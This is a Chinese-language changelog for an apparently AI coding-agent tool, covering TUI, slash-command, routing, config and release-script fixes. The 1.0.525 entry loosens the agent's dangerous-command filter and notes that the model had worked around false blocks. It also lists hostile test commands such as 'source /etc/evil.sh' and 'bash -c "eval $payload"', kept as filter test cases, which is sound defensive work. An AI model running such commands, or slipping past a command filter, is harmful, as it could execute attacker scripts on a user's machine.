- **`0xC000001D` 改落全内存 dump**（`gui/src-tauri/src/crash_log.rs`）：`MINIDUMP_WITH_THREAD_INFO | MINIDUMP_WITH_FULL_MEMORY`，Arc 头只能证明「已经坏了」，要找回是谁多 drop 了一次必须能扫描全堆的持有者。dump 仍只保留最近 3 份，全内存快照会挤掉更早的。

### 修复（TUI，连带并发会话在途改动）

- **选区复制重做**（`crates/sinocode-cli/src/tui.rs`）：内容区拖拽直接等于选中（普通/Shift 同效，不再占用拖拽滚动），滚动条拖拽/滚轮/键盘仍负责滚动；`Ctrl+C` / `Ctrl+Insert` 通过 OSC52 复制选区，跨输入模式优先于编辑态 `Ctrl+C` 的退出提示；选区松开后保留可反复复制，`Esc` 清除；复制反馈走瞬时状态提示，不写入对话历史。
- **斜杠命令对齐 CLI**（`crates/sinocode-cli/src/tui.rs`）：`handle_tui_slash` 改为路由到核心 `SlashCommand::parse` + `build_prompt`——agent 类命令（`/review`、`/test`、`/fix`、`/compact`、`/init` 等）转成 prompt 交给模型执行；新增本地命令 `/plan`、`/status`、`/model`、`/models`；`/save`、`/export`、`/rewind`、`/undo`、`/redo` 明确提示需 CLI；未知命令给出拼写建议；`/help` 列全量命令。发送路径抽出 `submit_message` 复用，斜杠生成的 prompt 不进输入历史。
- **快捷键提示条修正**（`crates/sinocode-cli/src/tui/render.rs`）：编辑态 `Tab` 现在先补全，提示改为「Tab:补全/面板」，并补上 `Ctrl+G:外部编辑`、`PgUp/Dn:翻页`、`Home/End:首尾`、`↑↓:移行/历史`；三段提示逐条对齐默认键位并精简。

### 优化

- **cargo 并发上限**（`.cargo/config.toml`）：`[build] jobs = 4`——本机 32 核默认会同时起 32 个 rustc/clippy-driver，全 workspace `--all-targets` 时内存被打爆（分配失败 + `STATUS_STACK_BUFFER_OVERRUN`），半写的 rmeta 又级联出 E0786/E0463 假错；需要更高并发时用 `$env:CARGO_BUILD_JOBS` 覆盖（环境变量优先）。

## [1.0.529] — 2026-10-30

本轮是 TUI 的一次结构性升级：对照 Pi 的 `packages/tui` 补齐视口/滚动、输入体验、流式渲染与渲染内核四大块——跟随底部滚动模型、鼠标滚轮与拖拽、应用级选区复制、输入历史与模糊补全、外部编辑器、steer 中途注入、工具卡片部分结果流式展示、ANSI 安全渲染、transcript 搜索、主题抽象与组件化。同时修掉 GUI 侧把带 `provider/` 前缀的模型名直发 API 的问题。

验证：`cargo test -p sinocode-cli` **251 通过 / 0 失败**（本轮 TUI 单测与渲染快照同步扩充）；fmt/clippy 无新增告警。

### 新增

- **视口与滚动模型**（`crates/sinocode-cli/src/tui.rs`、`tui/render.rs`、`tui/keymap.rs`）：`follow_bottom` + `scroll_offset` 双口径取代原来每帧把偏移钉回 0 的做法——流式输出不再把视口拽回顶部，用户上滚后新输出不拖走视图，滚回底部自动恢复跟随。新增 PgUp/PgDn（视口高 − 4 行上下文）、Ctrl+U/D 半页、Home/End 首尾、滚轮上下、左键拖拽按行差滚动；内容溢出时右缘滚动条，脱离跟随时右下角「↓ End:最新」跳转提示（文案跟随 keymap 绑定）。`TerminalGuard` 负责开关鼠标捕获（含 panic 恢复）。
- **应用级文本选区与复制**（`tui/selection.rs`）：Shift+拖动选中对话区文本（CJK 按显示列命中、多行以 `\n` 连接），松开即通过 OSC52 复制到系统剪贴板并提示，选中范围高亮；Esc 或普通点击清除。不再依赖终端自身的原生选择（鼠标捕获下需按 Shift）。
- **输入历史**（`tui.rs`）：发出过的消息进历史（相邻去重、封顶 100），编辑态光标在首行 ↑ / 末行 ↓ 时翻历史，浏览期间当前草稿完整暂存、↓ 到尽头还原。
- **模糊补全**（`tui/complete.rs`）：Tab 补全光标前 token，覆盖斜杠命令与文件路径，前缀命中优先于子序列（fuzzy）；多候选 Tab 循环、单候选（如目录）连补；任一编辑动作作废会话；无候选时回退为面板切换。
- **外部编辑器**（`tui.rs`）：编辑态 Ctrl+G 把草稿写入临时文件 → 挂起 TUI → 调 `$VISUAL`/`$EDITOR` → 读回替换草稿；挂起与恢复成对，编辑器异常退出也能恢复终端。
- **TUI 内 `/hotkeys`（别名 `/keys`）**（`tui.rs`、`tui/keymap.rs`、`commands.rs`）：按模式分组列出生效键位；CLI `sinocode hotkeys` 与 TUI 共用 `Keymap::summary_text()`，两处不再各自维护一份表。`Keymap::platform_extras` 按平台补键位别名（Windows 删词补 `Ctrl+Backspace`，Unix 用 `Ctrl+W`），只加别名不覆盖默认键。
- **滚轮速度加速**（`tui/wheel.rs`）：移植 Pi `wheel-scroll.ts` 的判定——孤立一格 1 行、快速滚动每格最多 6 行、burst/gesture 间隔判定 + 小数进位；macOS 本地终端不二次加速。
- **steer 中途注入**（`tui.rs`）：生成中提交的消息进共享 steer 队列，agent 循环在工具边界取用，实现「边跑边改指令」；排队 follow-up 在对话区以 `⏳ [排队 N]` 行可见。
- **transcript 全文搜索**（`tui.rs`、`tui/chat_doc.rs`）：`/find <词>` 大小写不敏感子串匹配，`n`/`N` 循环跳转，当前命中高亮强于其余命中；`/clear` 或清屏时清除搜索态。
- **主题抽象**（`tui/theme.rs`）：语义配色表 + 明暗两套，`SINOCODE_THEME=light` 切换，接入对话区着色与搜索高亮；主题纳入缓存签名，换主题即重建行。
- **组件级抽象**（`tui/component.rs`）：`Component` trait + 区域组件（`ChatView`/`EditorHost`/`ShortcutBar`/面板等），`ui()` 只做布局，绘制交给组件；组件可脱离 `ui()` 单独渲染到 `TestBackend`。

### 优化

- **脏标记渲染**（`tui.rs`）：终端/应用/任务/提交事件驱动重绘，空闲时跳过整帧构建，不再恒定 20fps 空转；Resize 同样走脏标记。
- **进行中工具卡片流式展示**（`tui.rs`、`tui/render_card.rs`）：参数增量 + 部分结果尾部——命令类工具（`run_command`/`bash`）执行中实时显示 stdout/stderr 末尾 8 行（stdout 灰、stderr 红）。TUI 的 agent 循环接上了执行器早就提供的 `output_callback`，执行器无需改动。
- **ANSI 转义内容安全渲染**（`tui/textutil.rs`）：剥离 CSI/OSC/两字节转义，消息正文、思考、流式输出、工具结果统一走该路径，避免命令输出里的控制序列污染界面。
- **跳转到上/下一条用户消息**（`tui/chat_doc.rs`）：Alt+↑/↓ 贴顶定位，靠 `ChatDocument.prompt_rows` 索引。

### 修复

- **GUI 模型名带前缀直发 API**（`gui/src-tauri/src/commands/chat.rs`）：改用路由解析出的裸模型名（`resolved_model`）发送；传入模型未匹配到任何提供商时回退默认提供商的默认模型，不再把 `provider/model` 形式的字符串原样丢给上游。

### 文档

- 新增 `docs/tui-pi-improvement-plan.md`：与 Pi 的能力对比矩阵、分阶段路线与各阶段实施记录（含已知边界）。
- 更新 `docs/pi-benchmark-deep-dive-2026-10-24.md`：补充本轮 TUI 对照结论。

## [1.0.528] — 2026-10-30

本轮聚焦 TUI/CLI 交互的 `Ctrl+C` 退出行为与界面细节，并补齐 GUI 新建会话快捷键的 Mac 适配与斜杠命令容错：TUI/CLI 里 `Ctrl+C` 不再直接退出，改为提示「请使用 /exit 来退出」（保留运行态中断与 Esc 停止本轮的语义）；TUI 底部编辑态提示条移除「Ctrl+C:退出」以与新行为一致；标题栏背景由灰色改为近黑；GUI 新建会话快捷键 `Ctrl+N` 增加 Mac `Cmd+N` 支持；未知斜杠命令（如 `/eixt`）会提示「你是要输入 /exit 吗？」。

验证：`cargo test -p sinocode-cli` 全绿（194 项，含快捷键提示条断言更新）；`cargo test -p sinocode-core` 含 `suggest_command` 单测（相邻交换/删字/大小写/精确不提示/过长不提示等 6 例）；GUI `npx tsc --noEmit` 通过。

### 修复

- **TUI/CLI 交互 `Ctrl+C` 不再退出**（`crates/sinocode-cli/src/interactive.rs`、`tui.rs`）：CLI 交互模式空闲态按 `Ctrl+C` 由原「再见！+ 退出」改为打印「请使用/exit来退出」并继续循环；TUI 编辑态 `Ctrl+C`（`QuitEditing`）由原直接退出 TUI 改为在对话区弹出系统提示「请使用/exit来退出」并留在编辑态。运行态的中断逻辑（CLI select 分支取消 token、TUI Esc 停止本轮）保持不变——`/exit`、`/quit`、`/q` 仍是正式退出入口。
- **TUI 底部提示条移除「Ctrl+C:退出」**（`crates/sinocode-cli/src/tui/render.rs`、`render_tests.rs`）：编辑态 `BAR_EDITING_DEFAULT` 去掉末尾 `Ctrl+C:退出`，同步更新对应单元测试断言，与新行为保持一致。
- **TUI 标题栏背景改近黑**（`crates/sinocode-cli/src/tui/render.rs`）：顶部标题栏（第一行）背景由 `Color::DarkGray` 改为 `Color::Black`，消除原本偏灰的条带。

### 新功能

- **GUI 新建会话快捷键支持 Mac `Cmd+N`**（`gui/src/components/Layout.tsx`）：原仅 `Ctrl+N`（Win/Linux）扩展为同时识别 `metaKey`，即 Mac 上 `Cmd+N` 也可新建会话；触发仍 `preventDefault` 并派发 `sinocode:new-session` 事件，由 `ChatPanel` 监听执行（复用「Agent 运行中禁止新建」拦截）。已确认 `src-tauri` 无 `Menu`/`accelerator` 绑定 `Cmd+N`，不会被 OS 菜单抢走。
- **未知斜杠命令相似纠错提示**（`sinocode-core/src/slash_commands.rs` 新增 `suggest_command`，接线至 `crates/sinocode-cli/src/slash/mod.rs` 与 `tui.rs`）：用户输入拼写近似但不存在的命令时，给出「你是要输入 /xxx 吗？」的人性化提示。采用 Damerau-Levenshtein（容忍相邻字符交换，如 `eixt`↔`exit`），候选集覆盖核心枚举命令与 CLI 专属字面量（`/exit`、`/q`、`/model`、`/plan` 等，与 `/help` 文案一致）；短命令容忍 2 处差异、长命令容忍 3 处，精确命中或差异过大则不强猜。CLI 三处未知命令分支（含 `/help <topic>`）与 TUI 未知命令分支均接入。

## [1.0.527] — 2026-10-30

本轮以 Pi 的 TUI/CLI 行为为参照做了一次系统性对齐：TUI 有了自己的本地斜杠命令层（不再把 `/xxx` 当普通文本发给模型），生成中 Esc 只停本轮而不是退出；`/goal set` 从「提示词增强」升级为真正注册到 Goal Gate；CLI/GUI 的 `/export`、`/rewind`、`/cost`、自定义命令不再空转；配置与 provider 写盘改为作用域感知，堵住跨作用域明文密钥物化。

验证：`cargo test --workspace` 全绿（core lib 2295 项、CLI 194 项、tools 638 项等，含新增 TUI、Goal、作用域写盘回归）；`cargo clippy --workspace --all-targets` 无 error；改动文件 `cargo fmt`；GUI `npm test` 420 项通过 / 1 跳过 + `npx tsc --noEmit` 通过。

### 新功能

- **TUI 本地斜杠命令层**（`crates/sinocode-cli/src/tui.rs`）：`/help`、`/clear`、`/cost`、`/quit` 在发送前本地执行，绝不把命令文本当用户消息发给模型；其余斜杠命令明确提示「请用 CLI 模式或 GUI」，同样不污染上下文。`/quit` 走统一的退出收尾（中止推理、恢复终端）。
- **TUI 生成中按 Esc 停止本轮**：此前 Esc 无条件退出整个 TUI，正在跑的推理被硬中断。现在生成中 Esc 只中止本轮（清理流式缓冲与待审批项，向历史写入「本轮推理已被用户停止」），空闲时 Esc 仍退出；聚焦工具卡片时 Esc 仍只取消聚焦。
- **`/goal set|clear|status` 真正接入 Goal Gate**（`crates/sinocode-core/src/agent/construct.rs`、`goal_evaluator.rs`、`agent/goal_gate.rs`）：`AgentLoop` 新增 `set_goal_condition` / `clear_goal_condition` / `goal_condition` 三件套；judge prompt 携带目标类型、描述与达成标准；注册目标本身即视为启用收尾仲裁（不再依赖 `goal_judge_before_stop`）。CLI 与 GUI 双端接入，`/model` 切换或自定义命令切模型导致引擎重建时目标条件一并搬运。
- **CLI 斜杠命令补全改由核心命令表生成**（`crates/sinocode-cli/src/completer.rs`）：主列表运行时取 `list_commands_with_category()`，不再手写常量；补全从此覆盖 `/tests`、`/docs`、`/fix`、`/verify`、`/goal` 等 16+ 条此前只在分发器里存在的命令，并补上 `/trust`、`/resume`、`/ambient`。自定义命令与内置名冲突时加载期告警（此前会被静默遮蔽）。
- **GUI 自定义命令真正执行**（`gui/src-tauri/src/commands/chat.rs`、`memory.rs`）：从与 CLI 同源的 `.sinocode/commands`、`.claude/commands` 加载命令并 `render_prompt(&args)`，不再把「执行自定义命令 /xxx」的空壳模板发给模型；GUI 补全列表合并自定义命令并新增 `custom` 分类（中英文案齐备）。
- **GUI `/export` 支持文件名与 `--json`**（`gui/src-tauri/src/persistence.rs`）：`/export 报告.md`、`/export --json data.json` 与 CLI 同语义，扩展名决定格式；文件名只取最后一段防路径穿越。`/cost` 改为本地账本直接回显（`detail` 显示明细），不再多一轮推理让模型转述。
- **`--yes` / `--no-save` 接线**（`crates/sinocode-cli/src/main.rs`）：两个参数此前是死参数（构造时硬编码 false）。现在 `--no-save` 真正阻止自动落盘，`--yes` 真正跳过审批提示。
- **provider / config 写入作用域**（`crates/sinocode-cli/src/provider_cmd.rs`、`commands.rs`、`cli_args.rs`）：`config set` 新增 `--scope user|project|active`，`provider remove` 自动定位提供商真正所在的配置文件（项目级优先），`provider magpie off/models` 同样到接入定义所在文件执行，并打印实际路径；`provider add` 对 `--api-key-env` 变量名做合法性预检（只允许字母、数字、下划线）。
- **`/batch` 使用真实 git worktree**（`crates/sinocode-cli/src/repl/status.rs`）：此前只是 `create_dir_all` 一个空目录，任务引用项目文件必报「不存在」，产物还会在结束时被 `remove_dir_all` 销毁。现在 `git worktree add --detach HEAD`，目录名带毫秒时间戳避免撞残留；任务结束后保留工作树并打印路径，由用户检查后自行 `git worktree remove`。非 git 仓库在启动前显式失败。

### 修复

- **审查/简化路径的悬空 `tool_calls` 毒化会话**（`crates/sinocode-cli/src/repl/review.rs`、`repl/run.rs`）：`/review`、`/simplify` 是一次性推理、没有工具执行方，却附带了 tools 定义，模型一旦返回 `tool_calls`，悬空的 `assistant(tool_calls)` 随会话持久化，`--resume` 加载即被 API 400 拒绝（tool_use 必须跟随 tool_result）。现在两条路径都不附 tools，非流式回退新增 `include_tools` 参数并传 `false`，历史里防御性只写正文。
- **TUI 展示级历史与会话权威历史分叉**（`crates/sinocode-cli/src/tui.rs`）：新增 `MessagesSynced`，后台循环每轮收尾（含推理失败、达到最大迭代次数）把带完整参数、会话唯一 `call_id` 与配对 `tool_result` 的权威历史整体推回界面；替换后按 `call_id` 重映射工具卡片的 `msg_index`（权威历史多出 tool 行会让下标整体后移，此前会让后续轮次卡片挂错消息或不再渲染）。发送前另有 `sanitize_history_for_api` 兜底：panic/abort 轮遗留的未配对 `tool_calls` 在发给 API 前剥离。非流式回退标记改为每轮独立重置，避免首轮回退后后续轮次重复入列正文。
- **流式响应块错误只告警不终止**（`tui.rs`）：SSE 断流/网络中断时此前发完 `StreamError` 还继续消费，界面已重置 `is_generating` 而循环仍在跑，用户再发消息会并发第二个推理任务。现在块错误立即终止本轮流式并交由调用方回退非流式；`StreamError` 也不再把半截错误文本塞进正文。
- **TUI panic 提示被备用屏吞掉**（`tui.rs`）：panic 默认输出在备用屏，随后 `LeaveAlternateScreen` 一起清掉，用户只看到闪退。现在 panic hook 先恢复主屏与原始模式，再走默认 hook，线索留在终端。
- **TUI `/clear` 在生成中被 `MessagesSynced` 复活**：生成中清空后后台任务收尾会整体换回旧历史，用户以为清空失败。现在生成中明确拒绝，等本轮结束再清。
- **折叠粘贴占位符可被用户内容误认**（`crates/sinocode-cli/src/tui_edit.rs`）：标记从 `{id}` 改为 `{id}:{nonce}`，nonce 为会话级随机口令；`expand`/`project` 只认本会话签发的标记，用户粘贴的同形私用区序列按普通内容处理，不再被静默替换或折叠。
- **CLI 交互模式 Ctrl+C 硬杀进程 / future 被 drop**（`crates/sinocode-cli/src/interactive.rs`）：进程启动时预注册常驻 `ctrl_c` 消费者，避免第一次 Ctrl+C 走系统默认行为跳过会话自动保存；推理与斜杠命令都改为 pinned future + `select!`，中断只取消 token，不会把已取出的 `agent_loop` 连同 future 一起丢掉（此前中断一次后所有消息都降级成简化循环，丢审批/压缩/检查点）。输入读取非 Interrupted/Eof 错误改为重试 3 次再退出。
- **CLI 审批提示阻塞 worker 线程**（`repl/run.rs`）：两处 `stdin().read_line` 移入 `spawn_blocking`，Ctrl+C 不再要等用户补按 Enter 才被处理。
- **单次 run 注入的 system prompt 到不了引擎**（`repl/run.rs`、`slash/mod.rs`）：`run_single` 开始把注入后的历史同步进 `AgentLoop`，结束再对称撤回；`agent.model` / 自定义命令的 model 切换现在会重建引擎并在结束后恢复原 provider 绑定；`allowed_tools` 在 AgentLoop 激活时无法生效的情况明确告警（仅简化循环路径生效）。
- **`/model` 切到未知模型名后每轮必失败**（`repl/controls.rs`）：非交互环境直接拒绝切换未知模型；交互环境先提示并确认 `[y/N]`。另修复 `rebuild_agent_loop` 丢失 `/goal` 目标条件。
- **配置写盘的作用域与敏感信息问题**（`crates/sinocode-core/src/config.rs`、`scripts` 无关）：新增 `load_scope_file`，写盘基线只含目标作用域自己的内容——此前用深合并结果做基线会把用户级明文 API Key、feishu secret 物化进项目级 `config.toml`（可能随 git 泄漏），且项目级配置存在时 `config set` 恒写用户级导致「改了不生效」。原子写临时文件名加入进程 id + 纳秒时间戳，避免并发保存互相截断。`config set` 未知键改为 fail-fast（脚本可感知拼写错误），`context_window` 与加载期同口径拒绝小于 1000，`default_provider` 写入前校验提供商存在。
- **删除 provider 后降级链留下悬空模型**（`crates/sinocode-core/src/provider_config.rs`）：`remove_provider` 改收 `&mut GeneralConfig`，同时清理 `fallback_models`、`auto_select_models`、`auto_fallback_model` 中只由被删提供商供应的条目并返回清单，CLI 明示被清除的模型；大小写不敏感清理密钥的逻辑保持不变。
- **插件提交号按字节切片可能 panic**（`commands.rs`）：`short_sha` 改为按字符取前 7 位，第三方 manifest 写坏成多字节 UTF-8 时不再炸。
- **检查点编号与回滚语义相反**（`crates/sinocode-cli/src/repl/status.rs`、`gui/src-tauri/src/commands/changes.rs`、`chat.rs`）：core 索引最旧在前，CLI `/rewind list` 此前 #1 是最旧、而 `/rewind 1` 回滚最新。现在 CLI/GUI 列表统一最新在前，GUI `/rewind N` 按 `rev().nth(n-1)` 解析、ID 前缀优先匹配最新；`/rewind list` 也真正 `rev().take(10)`。
- **GUI 系统斜杠命令仍会落到提示词模板**：`/export` 分支缺 `return`，导出成功后继续把「请将当前会话导出为…」发给模型；`/rewind 3` 等参数被静默当成「回滚最近」；`/custom` 只发空壳。均已按真实实现收口并 `return`。
- **TUI 参数静默忽略**（`crates/sinocode-cli/src/main.rs`）：`--tui` 与 `-p/--headless/--stdin` 同给时告警按 Headless 执行；TUI 模式下 `--resume`、`-m`、`--effort`、`--max-iterations` 不生效的逐项告警，不再让用户以为参数已起作用。
- **GUI 补全覆盖已输入参数**（`gui/src/components/ChatPanel.tsx`）：选择补全项时只替换命令 token，保留 `/cost detail` 这类已输入参数。
- **`provider remove` 在错误作用域报「不存在」**：按项目级 → 用户级定位真正定义文件，找到后在该文件删除并打印路径；`magpie off/models` 同样透明定位。

### 改进

- **斜杠命令描述区分端侧行为**（`crates/sinocode-core/src/slash_commands.rs`）：`/memory`、`/init`、`/test`、`/rewind` 等描述写明 CLI 与 GUI 各自实际做什么，不再让菜单文案承诺未实现的行为。
- **CLI 斜杠命令别名归一**（`crates/sinocode-cli/src/slash/mod.rs`）：`/compress`、`/spend`、`/rollback`、`/code-review`、`/mem`、`/task`、`/todo`、`/initialize` 等 parse 层承诺的别名现在与规范名同义，不再落进「未知命令」。
- **任务进度提示更宽**（`gui/src/components/Toast.tsx`）：最新步骤文本的截断阈值增加 48px，少截一截。
- **TUI 回归测试**：新增斜杠命令、Esc 停止、`MessagesSynced` 卡片重映射、流式错误回退、panic 安全网、粘贴 nonce 等覆盖（CLI 单测增至 194 项）。

## [1.0.526] — 2026-10-30

本轮三件事：模型选中值升级为带提供商前缀的 `provider/model` 格式，不同提供商提供同名模型时不再被按注册顺序静默调包；TUI 在 Windows 终端下的「每个键被处理两遍」修掉；发布脚本的 Gitee 附件上传路径修掉两处自我伤害（第 1 试必然因证书校验作废、请求体写超时被 30 秒判死），并堵住 PAT 落进日志的泄露路径。

验证：`cargo test --workspace --lib --bins` 全绿；GUI `npm test` 420 项通过 / 1 跳过 + `npx tsc --noEmit` 通过；`cargo clippy --workspace --all-targets` 无 error；改动文件 `rustfmt --edition 2021 --check` 逐个通过；`scripts/check-file-sizes.ps1` 通过（505 个文件，11 个预警）。上传改动另用本地 mock 服务器对抽出后的内嵌实现跑过 5 项验收：multipart 字节与 `Content-Length` 逐字节一致且非 chunked、201 → 退出码 0、4xx → 退出码 2 且不重试、连不上 → 重试用尽退出码 1 且日志无凭据、3MB@400KB/s 实测 7.9 秒（节流生效）。证书链路在真机网关上复测：certifi 握手失败，改用 Windows 根存储导出的 bundle 后 0.2 秒通过。

### 新功能

- **模型选中值改为 `provider/model` 前缀格式**（`gui/src/utils/modelGroups.ts`、`gui/src/components/ChatPanel.tsx`、`gui/src/components/Settings.tsx`、`crates/sinocode-models/src/router.rs`）：此前下拉框只保存裸模型名，而 `glm-4.7` 这类同名模型同时存在于智谱、scnet 等多个提供商，归属只能按提供商注册顺序猜，选中的往往不是实际调用的那个。现在选项值统一带 `provider/` 前缀（跨提供商重名模型不再做全局去重，仅在组内去重），路由 `find_provider_for_model` 增加第三轮按**最长已注册提供商名**剥前缀精确路由（提供商名本身可含 `/`，不能按首个 `/` 切分；`magpie/anthropic/claude` 这类只剥第一段，上游前缀保留），请求发往 API 的模型名剥掉前缀；`is_model_known`、`supports_images` 同步认前缀，否则子代理模型校验与运行时故障恢复会把用户明确选择的模型静默换成默认模型。旧配置里的裸模型名在读取时按 `default_provider` 优先定位归属并升级成新格式，Tauri 侧健康检查改走与路由同一套解析（新增 `resolve_provider_for_model`），不再各自维护一份匹配逻辑。

### 修复

- **发布脚本的 Gitee 附件上传第 1 试必然作废**（`scripts/publish.ps1` 的 `Send-AssetViaPython`）：requests 默认只信 certifi 的公共根集合，不含本机 TLS 网关重签证书用的企业 CA，所以每一次上传的 attempt 1 都在 0.1 秒报 `CERTIFICATE_VERIFY_FAILED`，日志里固定的「证书失败 → 代理拒连 → 第 3 次才成」三段就是这个。新增 `Get-RootCaBundle`，把 Windows 根证书存储（按指纹去重）导出成 PEM 交给 OpenSSL，7 天内复用缓存；bundle 缺失时退回 certifi 并在日志里显式警告，仍然校验失败才降 `verify=False`。
- **请求体写超时被硬编码成 30 秒**（同上）：`timeout=(30, 900)` 里的 30 秒实际是**整个请求体的写超时**——urllib3 在发送 body 前把 socket 超时设成 connect 分量，于是网关深检期间任何一次停滞超过 30 秒就整试判死（25MB 实测四条不同节奏的尝试全部卡在 30.1~30.7 秒）。现按体积与限速计算写超时（限速时 = 体积/速率 + 120 秒余量，全速 300 秒）。顺带修好 `-LimitRateKB`：它此前只作用于 .NET 备用路径，而 Python 才是主路径，等于这个开关在默认路径上根本不起作用；现在用只读节流包装让它在两条路径都生效，且仍保留 `Content-Length`（退化成 chunked 网关处理得更差）。剩余的重试失败是网关侧随机的 10054 隧道重置（同进程连发三次大 body 实测约 1/3 中招，与节奏和间隔无关），不是代码问题，据此把重试次数从 6 收敛到 4、退避从 10/20/30 秒缩到 5/10/15 秒。
- **TUI 在 Windows 终端下每个键被处理两遍**（`crates/sinocode-cli/src/tui.rs`）：Windows Terminal / conpty 对每次按键同时上报 `Press` 与 `Release` 两种事件（crossterm 0.24+，macOS/Linux 只报 `Press`），原实现不过滤，`Release` 被再处理一遍——字符插入两次（「你好」打成「你你好好」）、发送与审批等动作触发两遍。现只处理 `Press` 与按住不放的 `Repeat`，忽略 `Release`，并补一条覆盖三种按键事件类型的回归测试。
- **Gitee PAT 明文落进控制台与发布日志**（同上）：上传把凭据拼在 `?access_token=` 查询参数上，而 requests 的异常文本会连 URL 一起打印，1.0.525 发布日志里 attempt 2/3/4 的报错原文都带着完整 PAT。改为统一走 `Authorization: token` 请求头，并在打印前正则抹掉 `access_token=` / `token=` / `pat=` 兜底。子进程 stdout 是管道、Windows 用 cp936 编码，异常文本里的不可映射字节还会让 `print` 自己抛 `UnicodeEncodeError` 打断整轮上传，故 Python 侧日志改为纯 ASCII 并允许编码降级替换。

### 其他

- **CLI REPL 每轮输入前打印青色分隔线**（`crates/sinocode-cli/src/interactive.rs`）：提示符 `sinocode>` / `sinocode..` 一并着色为青色，非 TTY 时退回纯文本，避免管道与重定向里混入转义序列；本轮输出结束后不再重复打印分隔线，下一轮循环开头补新的。

## [1.0.525] — 2026-10-29

本轮收口三条会话记录里的线上问题：CLI 沙箱根不再被 GUI 的「上次打开的项目」状态劫持；`run_command` 不再把含 `source` / `exec` 字样的普通命令当危险命令硬拦；模型把「下一步动作」写进正文却不调用工具时不再半途静默结束，并新增 Goal Gate 收尾仲裁（`[agent] goal_judge_before_stop`）。

验证：`cargo test --workspace --lib --bins` 全绿；`cargo test -p sinocode-core --lib` 2292 项通过（含本轮新增 8 项回归测试）；`cargo test -p sinocode-cli` 184 项通过；`cargo clippy --workspace --all-targets` 无 error；改动文件 `rustfmt --edition 2021 --check` 逐个通过。CLI 项目根修复另有 py13 目录端到端验证（rpc 模式 + 管道交互）沙箱根正确落到 `D:\develop\pythonstudy\py13`。

### 修复

- **CLI 项目根优先级改为 `--project` > `SINOCODE_PROJECT_ROOT` > 当前目录**（`crates/sinocode-cli/src/main.rs`）：此前会把全局 `config.toml` 的 `general.project_root` 排在当前目录之前——该字段实际是 GUI「上次打开的项目」状态（`gui/src-tauri/src/commands/config.rs` 每次切换项目都会写回），导致在 `py13` 目录启动 CLI 时沙箱根被拉回 `D:\develop\sinocode`，「可信沙箱启动确认」展示的路径与用户所在目录不符。headless / rpc 模式的 `working_dir` 同步改为跟随该优先级，不再各自回落 `general.project_root`（`headless.rs`）；`config.rs` 的 `project_root` 字段注释补充说明其 GUI 状态语义，避免后续误用。

- **`run_command` 把普通命令误判为危险命令**（2026-10-29 20:59–21:00 会话多条命令被硬拦；`crates/sinocode-tools/src/executor/search_shell.rs`）：`has_shell_builtin_call` 判断 `source` / `exec` / `eval` 是否处在「命令名位置」时只沿空白回退找前置字符，逗号、路径分隔符、赋值号以及紧邻的中文等非 ASCII 字符一律落进保守拦截分支，于是 `Get-Command … | Format-List Name,Source`、`curl -o /tmp/source`、`git commit -m "docs: 说明 source 与 exec 的调用约定"` 这类正常命令被当成内建调用拒绝，模型被迫改走 `-F` 临时文件的变通写法。现按 shell 真实语义把这些前置字符归为参数 / 路径 / 赋值 / 单词内部上下文放行，仅 `;` `|` `&` `(` `{`、引号与反引号之后仍视为命令名位置，`)` `]` `}` 等维持旧有保守拦截。测试补入 8 条事故误杀命令与 5 条真危险命令（`source /etc/evil.sh`、`ls; source evil.sh`、`bash -c "eval $payload"`、`` `source /evil.sh` ``、`echo ${EMPTY}source /evil.sh`）。

- **长推演被当作最终回复、任务半途静默结束**（2026-10-29 21:11 事故；`crates/sinocode-core/src/agent/task_completion.rs` + `tool_recovery.rs`）：模型输出 16,073 字符英文推演、最后一句是「Let me check `run_command_shell` first.」、本轮零工具调用，被分类为 `Final` → 会话直接 `Completed`，用户既没看到完成也没看到总结。新增 `content_ends_with_pending_action`：只取最后一句（≤300 字符）判断是否为「让我… / 我这就… / Let me / I'll / now I'll」这类第一人称即将动手的表达，并显式排除「让我总结一下」「Let me know if…」「接下来你可以…」等总结与征询式收尾，避免误伤正常最终回复；`classify_assistant_step` 增加第 7.5 步，命中即判 `ThinkOnly` 走既有自愈续写而不是收尾。

- **headless（`sinocode -p`）不再把半截推演当产出**（`crates/sinocode-cli/src/headless.rs`）：旧实现只看开头意图短语与内容长度，长推演会直接作为结果返回。现复用主循环同一判定，连续 3 次「只在正文描述下一步、不调用任何工具」即把 `success` 置 false 并在输出里如实说明任务未完成。

### 新功能

- **Goal Gate 收尾仲裁**（`crates/sinocode-core/src/agent/goal_gate.rs`，配置项 `[agent] goal_judge_before_stop`，默认开启）：启发式规则判定可以停止（`Completed`）、但收尾既不是规范总结（无 `<summary-start>` / `## 任务完成`）又较长（≥800 字符）时，让独立 LLM judge 复核一次是否真的完成——原先这条路径是「默认放行」，21:11 那类半途推演正是从这里漏出去的。judge 判未完成则注入原因续写，每用户轮次最多仲裁 2 次（`MAX_STOP_ARBITRATIONS`，避免与 `MAX_GOAL_REACT = 12` 叠加成十几次额外模型调用），judge 调用或解析失败时维持原放行。judge 模型优先取 `goal_judge_model`，未配置则用当前提供商默认模型；不需要额外调用的场景（规范总结、短回复、等用户回答的提问式收尾）不会触发，关闭开关即回到旧行为。新增 6 项测试钉住事故正文被拦、judge 确认放行、开关关闭 / 规范总结 / judge 故障 / 预算用完四条不产生额外调用的路径。

## [1.0.524] — 2026-10-29

「让AI自行选择」升级为可拖动排序的模型链 + 兜底模型；并修复会话记录中连续发生的 edit_file / run_command 工具调用失败。

验证：`cargo test --workspace --lib --bins` 全绿；`cargo test -p sinocode-tools` 637 项通过；GUI `npm test` 419 项通过 + `tsc --noEmit` + `npm run build` 通过；`scripts/check-file-sizes.ps1` 通过。

### 新功能

- **自动选择改为顺序模型链**（`router.rs` / `config.rs` / GUI 设置页）：聊天框选择「让AI自行选择」时，按用户配置的列表从上到下逐个尝试，前一个不可用或请求失败就换下一个；列表全部不可用后使用**兜底模型**，兜底也不可用才回退默认提供商的默认模型。设置页支持添加/删除 + 拖动/上下按钮排序，列表与兜底一次性原子保存。
- **旧配置自动迁移**：已配置的「简单任务模型 / 复杂任务模型」在加载时自动转成顺序链，不覆盖用户已配置的新列表。
- **运行中故障切换沿同一顺序链**：模型超时 / 认证失败 / 限流 / 模型不可用时，按顺序链找到下一个尚未尝试的模型继续任务（原先只做一次 simple ↔ complex 互切）。

### 修复

- **edit_file 支持字符级近似匹配**：old_str 与文件仅差 1~2 个字符（丢点、制表符损坏等）时不再直接失败。仅在「行数一致 + 至少一行逐字锚点 + 逐行相似度 ≥0.90 + 整段平均 ≥0.93 + 总编辑距离 ≤5 + 唯一最佳窗口」时自动替换，并在结果中标注 `[近似匹配]`；结构性改写、重复片段、零锚点仍如实失败。
